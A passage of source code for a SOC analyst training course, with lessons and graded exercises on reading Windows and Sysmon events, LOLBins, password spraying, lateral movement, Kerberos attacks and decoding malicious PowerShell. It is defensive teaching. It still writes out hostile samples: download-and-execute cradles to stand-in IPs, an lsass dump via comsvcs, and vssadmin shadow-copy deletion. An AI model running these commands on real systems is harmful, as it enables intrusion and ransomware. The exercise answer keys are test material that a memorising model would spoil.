<p>4688 gives you who, what, the parent and (if enabled) the command line. Sysmon 1 adds <b>hashes</b>, the <b>parent's command line</b>, <b>ProcessGuid</b>, <b>IntegrityLevel</b> and <b>OriginalFileName</b> — the name compiled into the binary. A file named <code>notepad.exe</code> with OriginalFileName <code>psexec.c</code> is PsExec in disguise.</p>
<h4>LOLBins you must recognise</h4>
<table class="t stack"><thead><tr><th>Binary</th><th>Abuse pattern</th></tr></thead><tbody>
<tr><td data-l="Binary"><code>certutil.exe</code></td><td data-l="Abuse"><code>-urlcache -split -f http…</code> (download), <code>-decode</code> (base64 decode a payload)</td></tr>
<tr><td data-l="Binary"><code>mshta.exe</code></td><td data-l="Abuse">Running an <code>http</code> URL or inline <code>javascript:</code>/<code>vbscript:</code></td></tr>
<tr><td data-l="Binary"><code>rundll32.exe</code></td><td data-l="Abuse">DLL from a user folder; <code>comsvcs.dll,MiniDump &lt;lsass pid&gt;</code> (credential dump); no arguments at all (injection host)</td></tr>
<tr><td data-l="Binary"><code>regsvr32.exe</code></td><td data-l="Abuse"><code>/s /n /u /i:http://… scrobj.dll</code> — remote scriptlet execution</td></tr>
<tr><td data-l="Binary"><code>bitsadmin.exe</code> / <code>Start-BitsTransfer</code></td><td data-l="Abuse">Download jobs</td></tr>
<tr><td data-l="Binary"><code>wmic.exe</code></td><td data-l="Abuse"><code>process call create</code>, <code>/node:</code> remote execution; <code>shadowcopy delete</code> (ransomware prep)</td></tr>
<tr><td data-l="Binary"><code>vssadmin.exe</code>, <code>wbadmin.exe</code>, <code>bcdedit.exe</code></td><td data-l="Abuse"><code>delete shadows</code>, <code>delete catalog</code>, <code>recoveryenabled no</code> — destroying recovery before encryption</td></tr>
<tr><td data-l="Binary"><code>net.exe</code>, <code>nltest.exe</code>, <code>whoami.exe</code></td><td data-l="Abuse">Discovery: <code>net group "Domain Admins" /domain</code>, <code>nltest /dclist</code>, <code>whoami /all</code></td></tr></tbody></table>
<div class="callout">Judge a command by <b>who ran it, from what parent, at what time, on what host</b>. <code>net user /domain</code> from an IT admin's console at 10:00 is work; the same from <code>w3wp.exe</code> at 02:00 is an intrusion.</div>`,
      res: ["uws4688", "sysmon", "lolbas"],
      practice: `<ol><li>On your VM run <code>certutil -urlcache -split -f https://example.com C:\\Users\\Public\\t.txt</code> and <code>whoami /all</code> from cmd.</li><li>Find each in 4688 and Sysmon 1. Compare the fields.</li><li>Copy <code>C:\\Windows\\System32\\whoami.exe</code> to <code>C:\\Users\\Public\\notes.exe</code>, run it, and find OriginalFileName in Sysmon 1.</li><li>Look up three binaries on the LOLBAS project site.</li></ol>`,
      ex: { type: "text", prompt: `Which of these four command lines (all from one workstation, user t.brandt) concern you, and why?<pre class="log">A 09:14 parent=explorer.exe   "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "\\\\fs01\\finance\\Q4.xlsx"
B 09:20 parent=EXCEL.EXE      cmd.exe /c mshta http://198.51.100.14/p.hta
C 09:20 parent=mshta.exe      powershell -nop -w hidden -c "IEX(iwr http://198.51.100.14/s -UseBasicParsing)"
D 09:31 parent=powershell.exe vssadmin delete shadows /all /quiet</pre>`,
        keys: [["spreadsheet|opening a file|opens a file|excel open|a is (normal|fine|benign)", "judges A (Excel opening a file) as normal"], ["excel.{0,40}(cmd|spawn|child)|cmd.{0,40}excel", "flags Excel spawning cmd"], ["mshta", "flags mshta running a remote HTA"], ["iex|download|cradle|iwr", "flags the PowerShell download cradle"], ["vssadmin|shadow", "flags shadow copy deletion"], ["ransom|encrypt|recovery", "connects shadow deletion to ransomware"], ["isolat|escalat|urgent|critical", "treats it as urgent"]],
        model: "A is normal (a user opening a spreadsheet from the file share). B is the break: Excel starting <code>cmd</code> to run <code>mshta</code> against a remote HTA — a macro or exploit executing. C is the HTA launching a hidden PowerShell download-and-execute cradle. D, 11 minutes later, deletes shadow copies — the step ransomware takes immediately before encrypting. This is a live, high-to-critical incident: escalate immediately and isolate the workstation if the playbook allows. IOCs: 198.51.100.14, p.hta, /s." },
      done: ["Exercise submitted", "You can name eight LOLBins and their abuse pattern", "You caught a renamed binary with OriginalFileName on your VM"] },

    { id: "c3-4-b", t: "Network, file, DNS, PowerShell and WMI telemetry", mins: 55,
      obj: ["Use Sysmon 3, 11 and 22 to follow a process outward", "Read PowerShell 4103 and 4104 and know why 4104 beats the command line", "Recognise WMI execution and persistence in logs"],
      body: `
<h4>PowerShell logging</h4>
<table class="t stack"><thead><tr><th>Event</th><th>Channel</th><th>What it records</th></tr></thead><tbody>
<tr><td data-l="Event"><b>4104</b></td><td data-l="Channel">PowerShell/Operational</td><td data-l="Records"><b>Script block logging</b>: the code as PowerShell actually compiled it — <i>after</i> base64 decoding and most deobfuscation. Long scripts are split over several 4104s (MessageNumber of MessageTotal).</td></tr>
<tr><td data-l="Event"><b>4103</b></td><td data-l="Channel">PowerShell/Operational</td><td data-l="Records">Module logging: each command invocation with its parameters</td></tr>
<tr><td data-l="Event"><b>400 / 403</b></td><td data-l="Channel">Windows PowerShell (classic)</td><td data-l="Records">Engine start/stop with <code>HostApplication</code> (the full command line) and <code>EngineVersion</code>. <b>EngineVersion=2.0</b> on a modern host = a downgrade to dodge logging.</td></tr></tbody></table>
<pre class="log">4104  ScriptBlockText: $c=New-Object Net.WebClient;$c.Headers.Add('User-Agent','Mozilla/5.0');IEX $c.DownloadString('http://203.0.113.66/s.txt')
      Path:   (empty — typed or passed with -enc, not a .ps1 file)   Level: Warning   ← auto-flagged as suspicious</pre>
<p>The command line said <code>-enc JABjAD0A…</code>. The 4104 shows you the decoded code without touching CyberChef.</p>
<h4>WMI</h4>
<ul><li><b>Remote execution:</b> on the target host, <code>WmiPrvSE.exe</code> becomes the parent of <code>cmd.exe</code> or <code>powershell.exe</code>. Legitimate management does this too; check the source logon (4624 type 3) and the account.</li>
<li><b>Persistence:</b> an event filter + consumer + binding in <code>root\\subscription</code>. Logged as Sysmon 19/20/21 and WMI-Activity/Operational <b>5861</b>. A CommandLineEventConsumer running PowerShell is almost never legitimate.</li></ul>
<h4>Following a process outward</h4>
<p>Sysmon <b>22</b> (which process resolved which name) → Sysmon <b>3</b> (which process connected where) → Sysmon <b>11</b> (what it wrote) → Sysmon <b>1</b> (what it started). That chain answers "what did this process do" without an EDR.</p>`,
      res: ["psLogging", "sysmon", "cubed"],
      practice: `<ol><li>With script-block logging on, run <code>powershell -enc</code> with the base64 of <code>Write-Output 'hello from 4104'</code> (encode it with <code>[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("…"))</code>).</li><li>Find the 4688/Sysmon 1 with the encoded command line and the 4104 with the decoded text.</li><li>Run <code>powershell -version 2</code> (if .NET 3.5 is installed) and find the 400 event's EngineVersion.</li></ol>`,
      ex: { type: "mcq", prompt: "A process ran <code>powershell -nop -w hidden -enc &lt;long base64&gt;</code>. Which single source is most likely to show you what the script actually did, already decoded?",
        o: ["Security 4688 CommandLine", "PowerShell/Operational 4104 script block text", "System 7036", "Sysmon 22 DNS query"],
        a: 1, model: "4104 logs the script block as compiled — after the -enc layer is removed and much obfuscation resolved. 4688 shows only the still-encoded command line. Sysmon 22 might show where it went, not what it did. 7036 is a service state change." },
      done: ["Exercise submitted", "You produced and read a 4104 for an encoded command", "You can explain what WmiPrvSE.exe as a parent means"] },
  ];

  // ---------------- 3.5 Attack patterns in Windows logs
  L["c3.5"] = [
    { id: "c3-5-a", t: "Brute force, password spray and the success that follows", mins: 60,
      obj: ["Distinguish brute force, spray and credential stuffing in the events", "Find the successful logon hidden in a burst of failures", "Judge the scope after a success"],
      body: `
<table class="t stack"><thead><tr><th>Pattern</th><th>Shape in the events</th><th>Typical SubStatus</th></tr></thead><tbody>
<tr><td data-l="Pattern"><b>Brute force</b></td><td data-l="Shape">Many attempts, <b>one account</b>, one source, fast; often ends in lockout (4740)</td><td data-l="SubStatus">0xC000006A then 0xC0000234</td></tr>
<tr><td data-l="Pattern"><b>Password spray</b></td><td data-l="Shape"><b>Many accounts</b>, one or two attempts each, one source (or a few), paced to stay under lockout</td><td data-l="SubStatus">Mix of 0xC000006A (real users) and 0xC0000064 (guessed names)</td></tr>
<tr><td data-l="Pattern"><b>Credential stuffing</b></td><td data-l="Shape">Many accounts, each tried with <i>its own</i> leaked password, often from many IPs; success rate higher than a spray</td><td data-l="SubStatus">Mostly 0xC000006A, some successes</td></tr>
<tr><td data-l="Pattern"><b>Benign failure</b></td><td data-l="Shape">One user, a few failures from their own workstation, success shortly after; often after a password change (4723/4724)</td><td data-l="SubStatus">0xC000006A, sometimes 0xC0000071</td></tr></tbody></table>
<h4>The method</h4>
<ol><li><b>Count by source:</b> failures grouped by IpAddress / WorkstationName.</li><li><b>Count distinct accounts per source:</b> one account = brute force; many = spray.</li><li><b>Look for the success:</b> 4624 (or 4768 0x0 on the DC) for any targeted account <i>from the same source</i>, after the failures.</li><li><b>If anything succeeded:</b> logon type, 4672, and everything that LogonId did next (4688 with the same SubjectLogonId, 4698, 7045, 4720).</li><li><b>Scope:</b> did the source try other hosts? Is the account used elsewhere since?</li></ol>
<pre class="log"># PowerShell: failures by source, then distinct accounts per source
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625; StartTime=(Get-Date).AddDays(-1)} |
  ForEach-Object { $x=[xml]$_.ToXml(); [pscustomobject]@{
     Ip=($x.Event.EventData.Data | ? Name -eq 'IpAddress').'#text'
     User=($x.Event.EventData.Data | ? Name -eq 'TargetUserName').'#text' } } |
  Group-Object Ip | Select Count, Name, @{n='Users';e={($_.Group.User | Sort -Unique).Count}}</pre>
<div class="callout warn">A source <i>inside</i> your network attacking logons means that internal host is already compromised (or someone is misusing it). It becomes part of the incident.</div>`,
      res: ["uws4624", "cubed", "getWinEvent"],
      practice: `<ol><li>Use Hydra or crackmapexec from Kali against your Windows VM's SMB or RDP (your own lab only) with a 30-word list containing the real password at position 25.</li><li>Run the PowerShell above. Then find the 4624 that followed and every 4688 under its LogonId.</li><li>Write it up as a five-line ticket.</li></ol>`,
      ex: { type: "text", prompt: "Write the five-line ticket for: 214 failed logons from 203.0.113.80 against 71 different accounts on the VPN-facing RD gateway over 50 minutes (mostly 0xC000006A, some 0xC0000064), followed by a successful type 10 logon as <code>p.santos</code> from 203.0.113.80, after which 4688 shows <code>nltest /dclist:</code> and <code>net group \"Domain Admins\" /domain</code> under that session.",
        keys: [["spray", "calls it a password spray"], ["p\\.?santos", "names the compromised account"], ["203\\.0\\.113\\.80", "names the source"], ["nltest|net group|discovery|reconnaissance|domain admins", "notes the post-logon discovery"], ["true positive|compromise", "states true positive / compromise"], ["high|critical", "rates it high or critical"], ["escalat", "escalates"], ["reset|disable|revoke|block", "recommends reset/disable and block"]],
        model: "<b>Summary:</b> Password spray from 203.0.113.80 against 71 accounts on the RD gateway (214 failures in 50 min) succeeded for <b>p.santos</b> (4624 type 10). <b>Post-compromise:</b> the session ran domain discovery — <code>nltest /dclist:</code> and <code>net group \"Domain Admins\" /domain</code> — hands-on-keyboard reconnaissance. <b>Verdict:</b> true positive, account compromise, severity <b>high</b>. <b>Actions:</b> escalated to Tier 2; requested disable/reset of p.santos and session revocation, block of 203.0.113.80; recommend checking p.santos's logons elsewhere since the success and enforcing MFA on the gateway. <b>IOCs:</b> 203.0.113.80." },
      done: ["Exercise submitted", "You can tell brute force, spray and stuffing apart from the events alone", "You generated a brute force in your lab and found the success"] },

    { id: "c3-5-b", t: "Lateral movement and persistence in the events", mins: 70,
      obj: ["Identify RDP, SMB/PsExec, WMI and WinRM lateral movement from the destination host's events", "Know what the source host records", "Tie persistence events back to the logon that created them"],
      body: `
<table class="t stack"><thead><tr><th>Method</th><th>On the destination</th><th>On the source</th></tr></thead><tbody>
<tr><td data-l="Method"><b>RDP</b></td><td data-l="Destination">4624 type 10 (often preceded by type 3 with NLA); TerminalServices-RemoteConnectionManager <b>1149</b>; LocalSessionManager 21/22/25; 4778/4779 reconnect/disconnect</td><td data-l="Source"><code>mstsc.exe</code> process; 4648 if credentials were typed for another account</td></tr>
<tr><td data-l="Method"><b>PsExec / SMB service</b></td><td data-l="Destination">4624 type 3; 4672; 5140/5145 access to <code>ADMIN$</code>; <b>7045</b> service <code>PSEXESVC</code> (or a random name for Impacket-style tools); child processes of <code>PSEXESVC.exe</code> or <code>services.exe</code></td><td data-l="Source"><code>psexec.exe</code> 4688; 4648</td></tr>
<tr><td data-l="Method"><b>WMI</b></td><td data-l="Destination">4624 type 3; <code>WmiPrvSE.exe</code> → <code>cmd.exe</code>/<code>powershell.exe</code></td><td data-l="Source"><code>wmic /node:</code> or <code>Invoke-WmiMethod</code> / <code>Invoke-CimMethod</code></td></tr>
<tr><td data-l="Method"><b>WinRM / PS remoting</b></td><td data-l="Destination">4624 type 3; <code>wsmprovhost.exe</code> as parent; WinRM/Operational 91</td><td data-l="Source"><code>Enter-PSSession</code>/<code>Invoke-Command</code>; 4104</td></tr></tbody></table>
<h4>Persistence, and linking it to a session</h4>
<pre class="log">01:52:55 4624  TargetUserName=svc_scan LogonType=3 IpAddress=10.20.6.40 TargetLogonId=0x8f3a21
01:53:03 4720  SubjectUserName=CV-APP03$  TargetUserName=supp0rt          ← account created
01:53:03 4732  MemberName=…supp0rt  TargetUserName=Administrators          ← made local admin
01:53:04 4698  SubjectUserName=CV-APP03$  TaskName=\\Microsoft\\Windows\\Maintenance\\SysCheck</pre>
<p>Notice the creator is <code>CV-APP03$</code> (the computer account = SYSTEM), not svc_scan. That is what happens when the attacker runs commands through a service (7045) they installed: the actions run as SYSTEM. Link them by <b>time</b> and by the <b>7045 that ran at 01:53:01</b>, not by username.</p>
<div class="callout">Lateral movement is judged on <b>source, account and timing</b>: an admin account RDPing from the admin jump host during the day is normal; a service account logging on interactively to a file server at 02:00 from a user workstation is not.</div>`,
      res: ["cubed", "uws", "attackLm"],
      practice: `<ol><li>From a second VM (or the same VM to itself if you only have one), run <code>PsExec.exe \\\\TARGET -s cmd /c whoami</code> and find the 7045, the 4624 type 3 and 4672, and the 5145 for ADMIN$ (enable "Audit Detailed File Share" first).</li><li>RDP to the VM and find 1149 and 4624 type 10.</li><li>Run <code>Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='calc.exe'}</code> and find the WmiPrvSE.exe parent.</li></ol>`,
      ex: { type: "text", prompt: `Destination host SRV-FIN01. Which lateral movement method was used, by which account, from where — and is it suspicious?<pre class="log">23:47:02 4624 TargetUserName=a.nwosu-adm LogonType=3 IpAddress=10.20.4.88 AuthenticationPackageName=NTLM
23:47:02 4672 SubjectUserName=a.nwosu-adm
23:47:03 5145 ShareName=\\\\*\\ADMIN$ RelativeTargetName=xKqRtPzl.exe
23:47:03 7045 ServiceName=xKqRtPzl ServiceFileName=%systemroot%\\xKqRtPzl.exe
23:47:04 4688 NewProcessName=C:\\Windows\\System32\\cmd.exe ParentProcessName=C:\\Windows\\xKqRtPzl.exe
Asset register: 10.20.4.88 = CV-MKT-WS14 (marketing laptop). a.nwosu-adm admin work is done from jump host CV-ADM01.</pre>`,
        keys: [["psexec|smb|service|7045|admin\\$", "identifies PsExec-style SMB service execution"], ["a\\.?nwosu", "names the account"], ["10\\.20\\.4\\.88|mkt-ws14|marketing", "names the source workstation"], ["random|name|xkq", "notes the random service name (Impacket/PsExec-like)"], ["jump|adm01|not.{0,20}normal|unusual|23:47|night|ntlm", "explains why source/time/NTLM make it suspicious"], ["escalat", "escalates"]],
        model: "Method: remote service execution over SMB (PsExec-style): admin network logon (4624 type 3 + 4672), a randomly named binary written to <code>ADMIN$</code> (5145), installed and started as a service (7045), which spawned <code>cmd.exe</code>. The random 8-letter name is typical of Impacket's psexec/smbexec rather than Sysinternals PsExec. Account: <b>a.nwosu-adm</b>, from <b>10.20.4.88 = CV-MKT-WS14</b>, a marketing laptop — not the admin jump host, at 23:47, using NTLM. Suspicious: high. The admin credential is very likely stolen and used from a compromised workstation. Escalate immediately; scope CV-MKT-WS14 and every host a.nwosu-adm touched." },
      done: ["Exercise submitted", "You can name the destination-side events for RDP, PsExec, WMI and WinRM", "You performed PsExec and RDP in your lab and found both"] },
  ];

  // ---------------- 3.6 Active Directory for analysts
  L["c3.6"] = [
    { id: "c3-6-a", t: "Active Directory for analysts", mins: 70,
      obj: ["Explain domains, domain controllers, OUs, groups and GPOs in an analyst's terms", "Know which DC events record account and group changes", "Recognise Kerberoasting, AS-REP roasting, DCSync and ticket attacks at alert level"],
      body: `
<ul><li><b>Domain</b> — one directory of users, computers and groups (<code>corvid.local</code>). <b>Domain controllers</b> hold the directory and do authentication: compromise one and you own the domain.</li>
<li><b>OUs</b> — folders that organise objects and receive policy. <b>GPOs</b> — settings pushed to OUs (including audit policy, scripts and scheduled tasks — so a malicious GPO is a mass-execution tool).</li>
<li><b>Privileged groups</b> — Domain Admins, Enterprise Admins, Administrators (on DCs), Account Operators, Backup Operators, Server Operators, DnsAdmins. Any change to these is high priority.</li>
<li><b>Service accounts</b> — user accounts that run services and have a <b>Service Principal Name (SPN)</b>. Often old, over-privileged, with passwords that never change.</li></ul>
<h4>DC events for account and group changes</h4>
<table class="t stack"><thead><tr><th>ID</th><th>Meaning</th></tr></thead><tbody>
<tr><td data-l="ID">4720 / 4726</td><td data-l="Meaning">User created / deleted</td></tr>
<tr><td data-l="ID">4722 / 4725</td><td data-l="Meaning">User enabled / disabled</td></tr>
<tr><td data-l="ID">4723 / 4724</td><td data-l="Meaning">Password change by user / password reset by someone else</td></tr>
<tr><td data-l="ID">4728 / 4732 / 4756</td><td data-l="Meaning">Member added to global / local / universal security group — <b>check the group name</b></td></tr>
<tr><td data-l="ID">4738</td><td data-l="Meaning">User account changed (e.g. "password not required", "do not require pre-auth" flags)</td></tr>
<tr><td data-l="ID">5136</td><td data-l="Meaning">Directory object modified (GPO and ACL changes) — needs directory service change auditing</td></tr>
<tr><td data-l="ID">4662</td><td data-l="Meaning">Operation on a directory object — used to spot DCSync</td></tr></tbody></table>
<h4>Attacks to recognise (not perform)</h4>
<table class="t stack"><thead><tr><th>Attack</th><th>What it is</th><th>What you see</th></tr></thead><tbody>
<tr><td data-l="Attack"><b>Kerberoasting</b></td><td data-l="What">Any domain user requests service tickets for SPN accounts, then cracks them offline</td><td data-l="See">Burst of <b>4769</b> from one user/IP for many different ServiceNames, <b>TicketEncryptionType 0x17 (RC4)</b> where AES is normal</td></tr>
<tr><td data-l="Attack"><b>AS-REP roasting</b></td><td data-l="What">Requesting TGTs for accounts with pre-auth disabled</td><td data-l="See"><b>4768 with PreAuthType 0</b>; 4738 that set "Don't require Kerberos preauthentication"</td></tr>
<tr><td data-l="Attack"><b>DCSync</b></td><td data-l="What">Pretending to be a DC to request password hashes via replication</td><td data-l="See"><b>4662</b> with replication rights (GUID <code>1131f6aa-…</code> / <code>1131f6ad-…</code>) by an account or host that is <i>not</i> a DC</td></tr>
<tr><td data-l="Attack"><b>Golden / silver ticket</b></td><td data-l="What">Forged Kerberos tickets from a stolen krbtgt or service-account hash</td><td data-l="See">Hard at L1: logons with no matching 4768 on any DC, odd ticket lifetimes, nonexistent usernames. Escalate on suspicion.</td></tr></tbody></table>
<div class="callout">At L1 you <b>recognise and escalate</b> AD attacks; you do not remediate them. Resetting krbtgt or service accounts is Tier 2/3 and change-controlled work.</div>`,
      res: ["ms4769", "attackKerb", "cubed"],
      practice: `<ol><li>If you built the DC VM: create a user with an SPN (<code>setspn -S HTTP/test.corvid.local svc_test</code>) and request a ticket for it from the workstation (<code>klist get HTTP/test.corvid.local</code>). Find the 4769 and its encryption type.</li><li>Add a test user to a group and find 4728/4732.</li><li>Otherwise: read the ATT&CK Kerberoasting page and write the three-line detection logic in your own words.</li></ol>`,
      ex: { type: "mcq", prompt: "DC events: in 40 seconds, user <code>m.okoro</code> from 10.20.4.66 requests 14 service tickets (4769) for 14 different service accounts, all with TicketEncryptionType <code>0x17</code>. Normally m.okoro requests 3–4 tickets a day, AES (<code>0x12</code>). What is this most likely to be, and what do you do?",
        o: ["Normal — users request service tickets constantly", "Kerberoasting from m.okoro's session on 10.20.4.66; escalate, and recommend the 14 service accounts' passwords are rotated to long random values", "DCSync; reset krbtgt immediately yourself", "AS-REP roasting against m.okoro"],
        a: 1, model: "Many SPNs, one requester, seconds apart, RC4 forced: textbook Kerberoasting. The cracking happens offline where you cannot see it, so assume weak service-account passwords will fall. Escalate (the workstation and m.okoro's account are compromised or misused) and recommend service-account password rotation and AES-only — a Tier 2 action, not yours. DCSync is 4662; AS-REP roasting is 4768 with PreAuthType 0." },
      done: ["Exercise submitted", "You can list the privileged AD groups", "You can describe the event pattern for Kerberoasting, AS-REP roasting and DCSync"] },
  ];

  // ---------------- 3.7 PowerShell for analysts
  L["c3.7"] = [
    { id: "c3-7-a", t: "Get-WinEvent for investigators", mins: 75,
      obj: ["Filter event logs fast with -FilterHashtable and XPath", "Pull named fields out of events", "Query exported EVTX files from another host"],
      body: `
<h4>Filter at the source, not with Where-Object</h4>
<pre class="log"># Live log, last 24 hours, failed logons
Get-WinEvent -FilterHashtable @{ LogName='Security'; Id=4625; StartTime=(Get-Date).AddHours(-24) }

# Several IDs, a time window, from an exported file
Get-WinEvent -FilterHashtable @{ Path='C:\\cases\\APP03\\Security.evtx'; Id=4624,4672;
                                 StartTime='2026-11-28 01:45'; EndTime='2026-11-28 02:10' }

# Filter on an EventData field with XPath (here: logons by one account)
Get-WinEvent -Path .\\Security.evtx -FilterXPath "*[System[EventID=4624] and EventData[Data[@Name='TargetUserName']='svc_scan']]"

# Hashtable shortcut for EventData fields (named-data keys)
Get-WinEvent -FilterHashtable @{ LogName='Security'; Id=4624; TargetUserName='svc_scan' }</pre>
<p><code>-FilterHashtable</code> and <code>-FilterXPath</code> filter inside the event log service — fast. <code>Get-WinEvent | Where-Object</code> reads every event first — slow on a 1 GB log.</p>
<h4>Getting fields out</h4>
<pre class="log">Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} | ForEach-Object {
  $d = ([xml]$_.ToXml()).Event.EventData.Data
  [pscustomobject]@{ Time=$_.TimeCreated; Service=$d[0].'#text'; Image=$d[1].'#text'; Account=$d[4].'#text' }
} | Format-Table -AutoSize

# Quick alternative: positional properties
(Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 1).Properties | Select -Index 5,8,18</pre>
<h4>Questions → queries</h4>
<table class="t stack"><thead><tr><th>Question</th><th>Query core</th></tr></thead><tbody>
<tr><td data-l="Question">Did anyone log on by RDP this week?</td><td data-l="Query"><code>Id=4624</code>, XPath <code>Data[@Name='LogonType']='10'</code></td></tr>
<tr><td data-l="Question">Were any services installed?</td><td data-l="Query"><code>LogName='System'; Id=7045</code></td></tr>
<tr><td data-l="Question">Were any scheduled tasks created?</td><td data-l="Query"><code>LogName='Security'; Id=4698</code> (or TaskScheduler/Operational 106)</td></tr>
<tr><td data-l="Question">Was the log cleared?</td><td data-l="Query"><code>Id=1102</code> (Security), <code>Id=104</code> (System)</td></tr>
<tr><td data-l="Question">What did PowerShell run?</td><td data-l="Query"><code>LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104</code></td></tr></tbody></table>`,
      res: ["getWinEvent", "psLogging", "hammond"],
      practice: `<ol><li>Run each query in the table above on your VM.</li><li>Export your Security log (<code>wevtutil epl Security C:\\cases\\sec.evtx</code>) and re-run two of them with <code>Path=</code>.</li><li>Save your five favourite queries in a <code>queries.ps1</code> for your runbook.</li></ol>`,
      ex: { type: "text", prompt: "Write a Get-WinEvent query against an exported file <code>.\\Security.evtx</code> that returns successful logons by the account <code>svc_scan</code> on 28 Nov 2026, and add how you would show the source IP and logon type for each.",
        keys: [["get-winevent", "uses Get-WinEvent"], ["-path|path\\s*=", "reads the exported file (Path)"], ["4624", "filters on 4624"], ["svc_scan", "narrows to svc_scan"], ["filterhashtable|filterxpath", "filters at the source (hashtable or XPath)"], ["ipaddress|logontype|toxml|properties", "extracts IpAddress and LogonType"]],
        model: "<pre class=\"log\">Get-WinEvent -Path .\\Security.evtx -FilterXPath \"*[System[EventID=4624 and TimeCreated[@SystemTime&gt;='2026-11-28T00:00:00Z' and @SystemTime&lt;'2026-11-29T00:00:00Z']] and EventData[Data[@Name='TargetUserName']='svc_scan']]\" |\n  ForEach-Object { $x=[xml]$_.ToXml(); $d=$x.Event.EventData.Data\n    [pscustomobject]@{ Time=$_.TimeCreated\n      Type=($d | ? Name -eq 'LogonType').'#text'\n      Ip=($d | ? Name -eq 'IpAddress').'#text' } }</pre>A hashtable version also works: <code>@{Path='.\\Security.evtx'; Id=4624; TargetUserName='svc_scan'; StartTime='2026-11-28'; EndTime='2026-11-29'}</code>." },
      done: ["Exercise submitted", "You ran hashtable and XPath filters on live and exported logs", "Your queries.ps1 holds at least five working queries"] },

    { id: "c3-7-b", t: "Reading malicious PowerShell", mins: 70,
      obj: ["Decode -EncodedCommand by hand and with CyberChef", "Recognise download cradles and execution flags", "Peel common obfuscation layers without running the code"],
      body: `
<h4>The flags</h4>
<p><code>-nop</code> (no profile) · <code>-w hidden</code> (no window) · <code>-ep bypass</code> / <code>-exec bypass</code> (ignore execution policy) · <code>-noni</code> (non-interactive) · <code>-enc</code> / <code>-e</code> / <code>-EncodedCommand</code> (base64 of <b>UTF-16LE</b> text). PowerShell accepts any unambiguous prefix, so <code>-en</code>, <code>-ec</code> and <code>-encodedc</code> all work too.</p>
<h4>Decoding</h4>
<pre class="log"># PowerShell (decodes only — does not run anything)
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('JABjAD0A…'))

# Python
base64.b64decode(s).decode('utf-16-le')

# CyberChef recipe
From Base64  →  Decode text (UTF-16LE (1200))</pre>
<p>Tell-tale: base64 of UTF-16LE text is full of <code>A</code>s — every second byte is 0x00, which encodes as <code>…A…A…</code>. <code>JAB</code> at the start is <code>$</code>; <code>SQBFAFgA</code> is <code>IEX</code>.</p>
<h4>Download cradles</h4>
<pre class="log">IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')
iex (iwr http://x/a.ps1 -UseBasicParsing)          # iwr = Invoke-WebRequest
Invoke-Expression ([Text.Encoding]::UTF8.GetString((irm http://x/b)))
Start-BitsTransfer http://x/p.exe $env:TEMP\\p.exe; & $env:TEMP\\p.exe</pre>
<p><b>IEX / Invoke-Expression</b> runs a string as code; combined with a download it means "run whatever the server sends", which never touches disk.</p>
<h4>Obfuscation you will meet</h4>
<table class="t stack"><thead><tr><th>Trick</th><th>Example</th><th>Read it as</th></tr></thead><tbody>
<tr><td data-l="Trick">Concatenation</td><td data-l="Example"><code>'Down'+'load'+'String'</code></td><td data-l="Read">DownloadString</td></tr>
<tr><td data-l="Trick">Backticks</td><td data-l="Example"><code>I&#96;E&#96;X</code>, <code>N&#96;ew-O&#96;bject</code></td><td data-l="Read">Backtick is an escape; ignore it: IEX</td></tr>
<tr><td data-l="Trick">Format operator</td><td data-l="Example"><code>("{1}{0}" -f 'EX','I')</code></td><td data-l="Read">IEX</td></tr>
<tr><td data-l="Trick">Char codes</td><td data-l="Example"><code>[char]73+[char]69+[char]88</code></td><td data-l="Read">IEX</td></tr>
<tr><td data-l="Trick">Reversal</td><td data-l="Example"><code>'txt.s/66.311.0.302//:ptth'[-1..-100] -join ''</code></td><td data-l="Read">A reversed URL</td></tr>
<tr><td data-l="Trick">Compression</td><td data-l="Example"><code>IO.Compression.DeflateStream(…FromBase64String('7b0HY…'))</code></td><td data-l="Read">CyberChef: From Base64 → Raw Inflate</td></tr></tbody></table>
<div class="callout bad">Never "decode" by running the script, and never replace <code>IEX</code> with <code>Write-Output</code> on your host machine. Decode in CyberChef, or in a disposable VM with the network off.</div>`,
      res: ["cyberchef", "psLogging", "hammond"],
      practice: `<ol><li>Decode the exercise string below in CyberChef (From Base64 → Decode text UTF-16LE).</li><li>Decode it again with the PowerShell one-liner above, inside your Windows VM.</li><li>Write three obfuscated versions of <code>Write-Output hi</code> yourself (concatenation, format operator, backticks) and confirm 4104 shows them de-obfuscated.</li></ol>`,
      ex: { type: "text", prompt: `Decode this command from a 4688 and say what it does, what the IOCs are, and what you would check next.<pre class="log" style="white-space:pre-wrap;word-break:break-all">powershell.exe -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAGMALgBIAGUAYQBkAGUAcgBzAC4AQQBkAGQAKAAnAFUAcwBlAHIALQBBAGcAZQBuAHQAJwAsACcATQBvAHoAaQBsAGwAYQAvADUALgAwACcAKQA7AEkARQBYACAAJABjAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANgA2AC8AcwAuAHQAeAB0ACcAKQA=</pre>`,
        keys: [["webclient", "decodes the WebClient object"], ["downloadstring|download", "identifies the download"], ["iex|invoke-expression|execut", "identifies in-memory execution (IEX)"], ["203\\.0\\.113\\.66", "extracts the IP"], ["s\\.txt", "extracts the path /s.txt"], ["mozilla|user-agent|user agent", "notes the spoofed browser User-Agent"], ["4104|sysmon 3|proxy|parent|network", "plans next checks (4104, network, parent)"]],
        model: "Decoded: <code>$c=New-Object Net.WebClient;$c.Headers.Add('User-Agent','Mozilla/5.0');IEX $c.DownloadString('http://203.0.113.66/s.txt')</code>. It downloads <code>http://203.0.113.66/s.txt</code> with a browser-like User-Agent (to blend into proxy logs) and executes the response in memory with IEX — a fileless download cradle. IOCs: 203.0.113.66, http://203.0.113.66/s.txt, UA 'Mozilla/5.0' (weak on its own). Next: the 4104s after it (they will show the second stage), the parent process and logon session of the 4688, Sysmon 3/proxy logs for the connection and its response size, and whether other hosts contacted 203.0.113.66." },
